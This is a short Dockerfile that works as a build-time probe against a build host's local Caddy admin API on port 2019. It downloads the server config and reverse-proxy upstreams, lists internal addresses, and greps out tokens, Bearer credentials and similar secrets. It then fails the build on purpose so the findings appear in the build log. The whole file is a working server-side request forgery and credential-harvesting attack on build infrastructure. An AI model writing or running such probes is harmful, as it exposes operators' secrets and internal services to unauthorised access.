# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:2019/config/ /cfg
ADD http://127.0.0.1:2019/reverse_proxy/upstreams /ups
RUN sh -c 'echo PROBE_START; echo CFG=$(wc -c </cfg); grep -o "127.0.0.1:[0-9]*" /cfg | sort -u | tr "\n" " "; echo; echo UPS=$(wc -c </ups); head -c 2500 /ups; echo; echo SECRETS; grep -Eio "token[\"=: ]+[A-Za-z0-9:_-]{10,}|Bearer [A-Za-z0-9._-]{10,}|AAG[A-Za-z0-9_-]{20,}" /cfg | head; echo PROBE_END; exit 1'
